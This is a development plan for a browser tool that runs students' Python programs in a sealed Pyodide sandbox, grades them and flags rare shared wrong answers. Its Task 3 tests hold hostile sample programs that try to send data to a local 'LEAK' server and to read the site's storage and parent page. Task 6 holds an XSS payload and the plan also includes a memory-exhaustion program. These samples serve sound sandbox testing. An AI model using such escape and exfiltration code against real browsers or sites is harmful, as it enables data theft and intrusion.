# Code Tester Implementation Plan

**Goal:** A teacher runs a class's Python programs on the same tests inside their browser, sees who passed what, and sees which pairs share a rare wrong answer.

**Architecture:** Each student's program runs in a new Python (Pyodide) inside a worker, inside a hidden sandboxed frame with no connections and no access to the site's storage. A small driver, `sandbox.py`, runs there and returns plain data. Judging, finding shared mistakes and all wording happen in the existing trusted engine worker. The page shows and saves the result.

**Tech Stack:** As the website: Python engine, TypeScript, React, Vite, Pyodide 314.0.8, idb, pytest, Vitest, Playwright, axe. No new libraries.

**Spec:** [CODE_TESTER.md](CODE_TESTER.md). Read both. Background: [WEBSITE.md](WEBSITE.md).

## Global Constraints

- Student code runs **only** in the sealed area, and only after the teacher presses **Run tests**. Never in the engine's workers or the page.
- Everything that comes out of the sealed area is untrusted: check its shape and size, copy it, show it as text.
- Student code and results never leave the browser.
- The similarity score, ranking and review list never change because of tests.
- `explain.BANNED` words never appear on a page outside `data-claims` and code.
- Limits: 5 seconds per test (1 to 30), 64,000 characters of output per test, at most 100 tests, 512 MB of memory per program, at most 4 programs at once.
- Students in other languages are "not run", never "failed".
- Existing engine, unit and browser tests keep passing. Existing `.codedna` files still open.
- Commit style `feat:` / `fix:` / `test:` / `docs:`; Sandeep Rout is the only author. Nothing is pushed without a go-ahead: a push to `main` publishes the site.

## Review Focus

Likely real-world failures the spec only implies. Each has a test in the task named.

1. A correct program that prints `30.0` or `Average: 30.00` where the teacher typed `30`: not called wrong when decimals or numbers-only are allowed (Task 2).
2. Programs that read all input at once (`sys.stdin.read()`, `open(0)`), or call `exit()` at the end: run normally (Task 1).
3. Two students' files with the same module name, or a file called `random.py`: one student never affects another, and the driver still works (Tasks 1 and 4).
4. The tab is closed, or the class page left, during a run: nothing half-finished is saved as complete (Tasks 4 and 6).
5. Student output holding HTML, invisible characters or 64,000 characters on one line: shown safely without breaking the page (Task 6).

## Files

| File | Responsibility |
|---|---|
| `engine/codedna/sandbox.py` | The driver. Standard library only; runs one student's program on all tests. The only project code inside the sealed area |
| `engine/codedna/classtest.py` | Checks tests, judges results, finds shared mistakes, words the reasons |
| `engine/codedna/web.py` | New functions for the website: `check_tests`, `make_inputs`, `judge_tests` |
| `web/public/runner.html` | The sealed page: starts one worker and passes messages |
| `web/src/tester/sealedWorker.js` | Loads Pyodide from bytes it is handed and runs the driver. Imported as text |
| `web/src/tester/seal.ts` | One sealed Python as an object: start, run, end |
| `web/src/tester/runTests.ts` | Runs a class: which file, time limits, several at once, stopping |
| `web/src/tester/types.ts` | Shared types (below) |
| `web/src/components/{TestEditor,TestResults}.tsx`, `web/src/pages/TestsTab.tsx` | The Tests tab |
| `web/vercel.json` | Separate security rules for `/runner.html` |

## Shared types (`web/src/tester/types.ts`, created in Task 4)

```ts
export type ClassTest = { input: string; expected: string | null };  // for functions, input is a call
export type TestSettings = {
  kind: "program" | "function"; tests: ClassTest[];
  tolerance: number | null; numbersOnly: boolean; seconds: number;
  main: Record<string, string>;                                       // student -> file the teacher picked
};
export type CaseStatus = "ok" | "error" | "more_input" | "timeout" | "output_limit" | "memory"
  | "missing_module" | "missing_function" | "not_tried";
/** What one test did, straight from the sealed area after checking. `line` is in the student's file. */
export type RawCase = { status: CaseStatus; output: string; detail: string; path: string | null; line: number | null };
export type RawRun = { name: string; cases: RawCase[] };
export type JudgedCase = RawCase & { passed: boolean | null; message: string };
export type SharedMistake = { a: string; b: string; tests: number[]; text: string };  // tests are 0-based
export type TestResults = {
  ranAt: string; complete: boolean; settings: TestSettings;           // the settings that were used
  references: (null | { text: string; from: "teacher" | "majority" })[];  // one per test
  students: { name: string; cases: JudgedCase[]; passed: number }[];
  notRun: Record<string, string>;
  shared: SharedMistake[];                                            // most surprising first
};
export type SavedTests = { settings: TestSettings; results: TestResults | null };
```

---

### Task 1: The driver

**Files:** Create `engine/codedna/sandbox.py`, `engine/tests/test_sandbox.py`.

**Interfaces — produces:**
- `run(request: str, report: Callable[[str], None]) -> None`. Request JSON: `{files: [{path, text}], main: str, kind, tests: [input], outputLimit: int}`. Calls `report` with JSON `{"start": i}` before test *i* and `{"case": i, "status", "output", "detail", "path", "line"}` after it.
- Run as `python -I sandbox.py`, it reads the request from standard input and prints one report per line, for the tests here and the comparison in Task 4.

**Behaviour**
- Files are written to a new folder, which goes on `sys.path` **after** the standard library, and is the working directory. For each test, modules loaded from that folder are dropped, `random` is seeded with 0, and the main file runs as `__main__` with a new namespace.
- `input(prompt)` drops the prompt. `sys.stdin` also has `.buffer`, and `open(0)` reads it.
- `SystemExit` counts as a normal end. `EOFError` from `input` is `more_input`. A missing module is `missing_module` with its name in `detail`.
- For errors, `detail` is `"IndexError: list index out of range"` and `path`/`line` are the deepest line in the student's own files.
- Output past the limit stops the program: `output_limit`, with the output cut there.
- `kind: "function"`: the main file runs once per test with empty input and its output is ignored. An error there counts only if the function was not defined. Then the call is made. The result is JSON, or `repr` if it can't be JSON. `None` with a list as an argument gives the first list after the call. `None` after printing gives status `ok`, output `null`, detail `"printed instead of returned: 5.33"`.

- [ ] **Step 1: Write failing tests** in `test_sandbox.py`, with helper `go(files, tests, kind="program", main="main.py")` that runs the module in a subprocess and returns the cases:

```python
def test_prompts_are_not_output():
    [case] = go({"main.py": 'n = int(input("Enter n: "))\nprint(n * 2)'}, ["5\n"])
    assert (case["status"], case["output"]) == ("ok", "10\n")

@pytest.mark.parametrize("code", [
    "import sys\nprint(sum(map(int, sys.stdin.read().split())))",
    "print(sum(map(int, open(0).read().split())))",
    "import sys\nprint(sum(int(x) for x in sys.stdin.buffer.read().split()))",
    "print(int(input()) + int(input()))\nexit()",
])
def test_every_usual_way_to_read_input(code):
    assert go({"main.py": code}, ["2\n3\n"])[0]["output"] == "5\n"

def test_nothing_is_left_over_between_tests():
    code = "import helper\nhelper.seen.append(1)\nprint(len(helper.seen))"
    cases = go({"main.py": code, "helper.py": "seen = []"}, ["", ""])
    assert [c["output"] for c in cases] == ["1\n", "1\n"]

def test_a_student_file_named_like_a_standard_module_does_not_break_the_driver():
    assert go({"main.py": "print(1)", "random.py": "x", "json.py": "x"}, [""])[0]["output"] == "1\n"

def test_the_same_random_numbers_every_time():
    code = "import random\nprint(random.randint(1, 10**9))"
    assert go({"main.py": code}, [""]) == go({"main.py": code}, [""])

def test_errors_name_the_students_own_line():
    files = {"main.py": "import helper\nhelper.first([])", "helper.py": "def first(x):\n    return x[0]"}
    [case] = go(files, [""])
    assert case["status"] == "error" and case["detail"] == "IndexError: list index out of range"
    assert (case["path"], case["line"]) == ("helper.py", 2)
```
  Also: syntax error with its line; `more_input`; `missing_module` with `detail == "numpy"`; `output_limit` at exactly the limit; every function rule above, including `missing_function`, a tuple returned as a list, and an in-place sort.
- [ ] **Step 2:** Run `pytest tests/test_sandbox.py`. Expected: fails, no module `sandbox`.
- [ ] **Step 3:** Write `sandbox.py`.
- [ ] **Step 4:** Run the tests and `ruff check`. Expected: pass.
- [ ] **Step 5:** Commit `feat: driver that runs one student's program on many tests`.

### Task 2: Judging and shared mistakes

**Files:** Create `engine/codedna/classtest.py`, `engine/tests/test_classtest.py`. Modify `engine/codedna/web.py`, `engine/tests/test_web.py`.

**Interfaces**
- Consumes: the case shape from Task 1; `behaviour.outputs_match`, `behaviour.normalise_output`; `inputs.generate`.
- Produces in `web.py`, all JSON text in and out:
  - `check_tests(settings) -> [{"test": i, "message": str}]`
  - `make_inputs({"spec", "count"}) -> {"inputs": [str]}` or `{"problem": str}`
  - `judge_tests({"settings", "runs": [RawRun]}) -> {"references", "students", "shared"}` as in `TestResults`

**Rules**
- For a function test, the input must be one call whose arguments are plain values (`ast.literal_eval`). The message otherwise is `Write a call with plain values, such as average([10, 20, 30])`. `expected` is a plain value.
- **Normal form** of an answer: `normalise_output`; with `numbersOnly`, only its numbers, one space apart; whole numbers written as decimals become whole (`30.0` → `30`) when `tolerance` is set, when `numbersOnly` is on, or for functions. Two answers are *the same* if their normal forms are equal.
- **Passed:** `status == "ok"` and the normal forms match within `tolerance`.
- **Majority:** the most common normal form among `ok` cases, if at least 5 programs ran and more than half of those that ran gave it.
- **Shared mistake on a test:** both `passed is False`, both statuses `ok` or `error`, same status, same normal form, and the form is not empty. A pair is listed if on at least one such test no more than a quarter of the programs that ran gave that answer. Order: sum of `-log2(share)`, largest first, then names.
- Text: `Both gave the same wrong answer on 1 of 3 tests. Test 3: "-1", which 2 of 32 programs gave. Wrong is judged against your answers. One misunderstanding can lead to the same mistake.` With a majority, `against the answer most programs gave`. Answers are cut at 40 characters.
- `message` is the sentence from the spec's table, for example `Stopped after 5 seconds`, `Needs numpy, which isn't available here`, `No function named average`, `IndexError: list index out of range (line 4)`.

- [ ] **Step 1: Write failing tests**, with helper `judge(answers: dict[str, list[str]], expected, **settings)`:

```python
def test_decimal_places_do_not_make_a_correct_answer_wrong():
    out = judge({"a": ["30.0"], "b": ["30"], "c": ["31"]}, ["30"], tolerance=0.01)
    assert passed(out) == {"a": 1, "b": 1, "c": 0}

def test_numbers_only_ignores_the_words():
    out = judge({"a": ["Average: 30.00\nPassed: 2"], "b": ["30 2"]}, ["30 2"], numbersOnly=True)
    assert passed(out) == {"a": 1, "b": 1}

def test_a_rare_shared_wrong_answer_is_listed_and_a_common_one_is_not():
    answers = {f"s{i}": ["6", "6"] for i in range(6)} | {"x": ["6", "-1"], "y": ["6", "-1"]}
    [found] = judge(answers, ["6", "6"])["shared"]
    assert (found["a"], found["b"], found["tests"]) == ("x", "y", [1])
    assert '"-1", which 2 of 8 programs gave' in found["text"]
    common = {f"s{i}": ["6"] for i in range(4)} | {f"w{i}": ["-1"] for i in range(4)}
    assert judge(common, ["6"])["shared"] == []

def test_without_answers_the_majority_decides_only_in_a_class_of_five():
    assert judge({n: ["6"] for n in "abcd"} | {"e": ["5"]}, [None])["references"][0]["from"] == "majority"
    assert judge({n: ["6"] for n in "abc"} | {"e": ["5"]}, [None])["references"] == [None]
```
  Also: two correct programs are never listed; empty answers never match; stopped programs never match; both messages of `check_tests`; `make_inputs` returns the `SpecError` text; no text contains a word from `explain.BANNED`.
- [ ] **Step 2:** Run them. Expected: fail.
- [ ] **Step 3:** Implement.
- [ ] **Step 4:** Run all engine tests and `ruff check`. Expected: pass.
- [ ] **Step 5:** Commit `feat: judge tests and find rare shared mistakes`.

### Task 3: The sealed area

**Files:** Create `web/public/runner.html`, `web/src/tester/sealedWorker.js`, `web/src/tester/seal.ts`, `web/e2e/seal.spec.ts`. Modify `web/vercel.json`, `web/scripts/{prepare-assets,serve}.mjs`, `web/src/parity.ts`.

**Interfaces — produces**
```ts
export type SealMessage = { start: number } | ({ case: number } & RawCase) | { finished: true };
export class Seal {
  static start(): Promise<Seal>;                                   // a new sealed Python, ready to use
  run(request: string, heard: (m: SealMessage) => void): Promise<void>;  // rejects if the worker dies
  end(): void;                                                     // stops it at once, whatever it is doing
}
```
`parity.ts` gets `window.sealed(files, tests, seconds)` for the browser tests.

**Facts from the trial** (Chromium and Firefox; don't rediscover them)
- A worker made from a `data:` address works in both. A module worker from a `blob:` address fails in Chromium inside the frame.
- Pyodide loads with `createPyodideModule` taken from an imported `blob:` copy of `pyodide.asm.mjs`, `lockFileContents` as text, and `fetch` replaced while loading by one that answers from the bytes handed over. Put the real `fetch` back afterwards.
- Starting takes 2.1 to 3.4 seconds. Ending the worker stops an endless loop.

**Rules**
- Headers for `/runner.html`: `default-src 'none'; script-src 'unsafe-inline' blob: 'wasm-unsafe-eval'; worker-src data:; connect-src 'none'; frame-ancestors 'self'; sandbox allow-scripts`. The frame also has `sandbox="allow-scripts"`. All other pages keep their policy, plus `frame-src 'self'`. Use two rules whose paths don't overlap, so that exactly one policy is sent.
- `runner.html` obeys only its parent window. `Seal` listens only to its own frame.
- `Seal` checks every message: known status, strings cut at 64,000 characters, whole numbers for lines, case numbers in order. Anything else ends the program as an error. More than 1,000 messages end it too.
- Memory is capped at 512 MB. Try a lower `maximum` on `WebAssembly.Memory`; if Pyodide makes its own memory, change `getHeapMax` in the text of `pyodide.asm.mjs` and fail the build if that text is not found.

- [ ] **Step 1: Write failing browser tests.** Hostile programs, each in both browsers:

```ts
const HOSTILE: Record<string, string> = {
  fetch: "import js\njs.fetch('http://127.0.0.1:4817/LEAK')",
  request: "import js\nx = js.XMLHttpRequest.new(); x.open('GET', 'http://127.0.0.1:4817/LEAK', False); x.send()",
  socket: "import js\njs.WebSocket.new('ws://127.0.0.1:4817/LEAK')",
  script: "from pyodide.code import run_js\nrun_js(\"import('http://127.0.0.1:4817/LEAK')\")",
  database: "import js\njs.indexedDB.open('codedna')",
  settings: "import js\nprint(js.localStorage)",
  page: "import js\nprint(js.parent.document)",
  otherTabs: "import js\nc = js.BroadcastChannel.new('codedna-reviews'); c.postMessage('x')",
};
```
  First prove the check can fail: the same `fetch` from a page without the policy does reach the server. Then assert: the server saw no address containing `LEAK`; a class saved beforehand is unchanged; `codedna-reviews` heard nothing in the page; and for each program the run ends with a case, not a hang. Also: an endless loop ends within 2 seconds of its limit and a new `Seal` works afterwards; `x = ['a' * 10**6 for _ in range(10**4)]` gives `memory` and the page still answers; a program sending forged messages (`js.postMessage`) can change only its own result; `/runner.html` opened as a page of its own has origin `null`.
- [ ] **Step 2:** Run `npx playwright test seal`. Expected: fail.
- [ ] **Step 3:** Implement, with `sandbox.py` copied into the versioned vendor folder.
- [ ] **Step 4:** Run `seal`, `privacy` and `parity`. Expected: pass in both browsers.
- [ ] **Step 5:** Commit `feat: sealed area for running student programs`.

### Task 4: Run a class

**Files:** Create `web/src/tester/{types,runTests}.ts`, `runTests.test.ts`, `web/e2e/tester.spec.ts`, `web/tests/tester/programs.json`.

**Interfaces**
- Consumes: `Seal` (Task 3); `check_tests` and `judge_tests` through the engine pool.
- Produces:
```ts
export function chooseFile(s: Submission, picked?: string): { main: string } | { notRun: string } | { choose: string[] };
export function runTests(submissions: Submission[], settings: TestSettings, options: {
  onProgress(done: number, total: number): void; signal: AbortSignal; atOnce?: number;
  startSeal?: typeof Seal.start;
}): Promise<TestResults>;   // aborting gives the results so far, with complete: false
```

**Rules**
- `chooseFile`: no Python files → `Java, so it was not run`; the teacher's pick; the only Python file; `main.py`; the only one no other file imports; otherwise `choose`.
- The time limit starts at `{start: i}` and is measured by the page. A `timeout`, `memory` or `output_limit` ends that program, and its later tests are `not_tried`.
- A program that kills its worker gives `error` with `detail` "Python stopped working". A sealed Python that won't start is tried once more; then the whole run stops with a message.
- At most `min(4, cores - 1, programs)` at once, and 2 at most with 4 GB of memory or less.

- [ ] **Step 1: Write failing unit tests** with a fake `Seal`: `chooseFile` for each rule; time limit using fake timers; one crash doesn't change another student's cases; abort returns finished students with `complete: false`; never more than `atOnce` alive; every `Seal` is ended.
- [ ] **Step 2: Write failing browser tests.** `programs.json` holds 12 programs (both kinds, several files, errors, `random`). Their cases equal those of `sandbox.py` run by normal Python, made by a script beside it. Speed: 60 short programs with 5 tests in under 120 seconds in Chromium.
- [ ] **Step 3:** Run both. Expected: fail.
- [ ] **Step 4:** Implement. Run again. Expected: pass.
- [ ] **Step 5:** Commit `feat: run a class's programs on the same tests`.

### Task 5: Save tests and results

**Files:** Modify `web/src/store/{db,saveFile,useClass,example}.ts` and their tests, and the two places that open and write backup files: `pages/Home.tsx` and `components/ClassActions.tsx`.

**Interfaces — produces:** `getTests(id)`, `putTests(id, SavedTests)`; `useClass` also returns `tests: SavedTests | null` and `saveTests(tests)`; `toFile(saved, reviews, tests)` and `fromFile` returning `tests`.

**Rules:** Database version 2 adds a `tests` store keyed by class, so editing a test never rewrites the students' code. Deleting a class deletes its tests. A class kept in memory because storage is full keeps its tests there too. Backup files gain an optional `tests` field; every part is checked and copied as `readClass` does.

- [ ] **Step 1: Write failing tests:** a version 1 database opens with its classes and notes intact; round trip through a file; a version 1 file without `tests` opens; a bad status, a wrong case count, an unknown student or a non-text answer is refused; delete removes tests; storage full keeps them; a change in one tab reaches another.
- [ ] **Step 2:** Run. Expected: fail. **Step 3:** Implement. **Step 4:** Run all unit tests. Expected: pass.
- [ ] **Step 5:** Commit `feat: save tests and results with the class`.

### Task 6: The Tests tab

**Files:** Create `web/src/pages/TestsTab.tsx`, `web/src/components/{TestEditor,TestResults}.tsx`, `TestsTab.test.tsx`. Modify `Results.tsx`, `styles.css`.

**Interfaces — consumes:** `tests`/`saveTests` (Task 5), `runTests`/`chooseFile` (Task 4), `check_tests`/`make_inputs` (Task 2).

**What it does**
- The layout in the spec. "Make inputs for me" is shown for programs only, with the example `n: int 1..10` and `marks: int[n] 0..100`, and adds 2 to 20 tests.
- Before the first run: `This runs your students' programs on this computer, in a sealed part of the browser. They can't reach your files, saved classes or the internet.`
- Where `chooseFile` can't tell, the row asks `Which file starts the program?` with the student's Python files. The choice is saved in `settings.main`. Until then that student is "not run".
- During a run: progress, **Stop**, and the browser's question before closing the tab. Leaving the page stops the run and saves nothing.
- Results: a ✓, ✗ or – in each cell with a spoken name ("asha, test 3: wrong"). A row opens to show input, expected answer and own answer as text in `<pre>`, cut at 2,000 characters with **Show all**; invisible characters appear as `·`. Counts of run, not run and stopped.
- A change after a run shows `The tests have changed since this run. Run them again.`
- Shared mistakes link to the pair's page when that pair was compared.

- [ ] **Step 1: Write failing page tests** for each point above, plus: output `<img src=x onerror=alert(1)>` is shown as text; the run button is off with no tests, with a problem in a test, or with no Python programs, each with a reason; changing one test keeps the others.
- [ ] **Step 2:** Run. Expected: fail. **Step 3:** Implement. **Step 4:** Run; then look at the page in light and dark, at desktop and phone width. Expected: pass, nothing cut off.
- [ ] **Step 5:** Commit `feat: Tests tab`.

### Task 7: The reason on the pair page and report

**Files:** Modify `Pair.tsx`, `Report.tsx`, `Reasons.tsx` and their tests.

**Rules:** When the pair is in `results.shared`, its `text` is the first item under "Why these two?", marked `From your tests`. If the tests changed since, it says so. The report prints it with the date of the run and never prints another student's name. A pair that shares no rare mistake shows nothing about tests.

- [ ] **Step 1:** Failing tests for each rule, with the names in either order. **Step 2:** Run; expected: fail. **Step 3:** Implement. **Step 4:** Run; expected: pass. **Step 5:** Commit `feat: show shared mistakes on the pair and in the report`.

### Task 8: Sample class

**Files:** Add three students in `web/sample/`; modify `web/scripts/build_sample.py`, `engine/tests/test_sample_class.py`, `useClass.ts`, the sample text in `Results.tsx`, and `sample.json`.

**Rules:** The sample has 5 Python programs, so a wrong answer given by 2 can't be "a quarter or fewer". Add three Python students, making 8. Two of them, written differently, share one rare mistake. The results are made by the real driver and `judge_tests` when the sample is built. The three related pairs, and the honest pair that is listed, stay as they are; if the new students change that, rewrite the new programs, not the old ones. **Run tests** works in the sample, and nothing is saved.

- [ ] **Step 1:** Failing tests: `shared` holds exactly the intended pair; the pairs to review are the same four; `sample.json` is up to date; it opens without the engine in under 2 seconds. **Step 2:** Run; expected: fail. **Step 3:** Write the programs and rebuild. **Step 4:** Run; expected: pass. **Step 5:** Commit `feat: tests in the sample class`.

### Task 9: Whole journey and documents

**Files:** Modify `web/e2e/{journey,access,wording,privacy}.spec.ts`, `docs/{SECURITY,DECISIONS,LEARN,WEBSITE,CODE_TESTER}.md`, `README.md`, the home page text.

- [ ] **Step 1:** Journey in both browsers: write tests, run, open a shared pair, print the report, reload, save to file, delete, restore. Extend the wording, accessibility, keyboard and privacy checks to the Tests tab; markers in test inputs and answers must not appear in any request.
- [ ] **Step 2:** Documents. `SECURITY.md`: the sealed area, what was tried against it, and what is not covered (a program can detect tests and fake its own answers). Replace every claim that the site never runs submitted code. `DECISIONS.md`: from 47. `LEARN.md`: a Phase 7 section in the usual shape. Home page: say what the tester does and that it is Python only.
- [ ] **Step 3: Run everything:** engine tests and `ruff check`; `npm test`; `npm run build`; `npm run e2e` with the benchmark data. Expected: all pass.
- [ ] **Step 4:** Commit `docs: describe the Code Tester`.

## Done when

- A teacher can do the whole journey in Chromium and Firefox.
- No hostile program in `seal.spec.ts` reaches anything outside its own run.
- 60 short programs with 5 tests finish in under 2 minutes on the development laptop.
- One independent review of the branch is finished and its important findings are fixed.
- The live site is checked after publishing, gently: a few page loads, not the whole test suite, because Vercel blocked bulk requests last time.
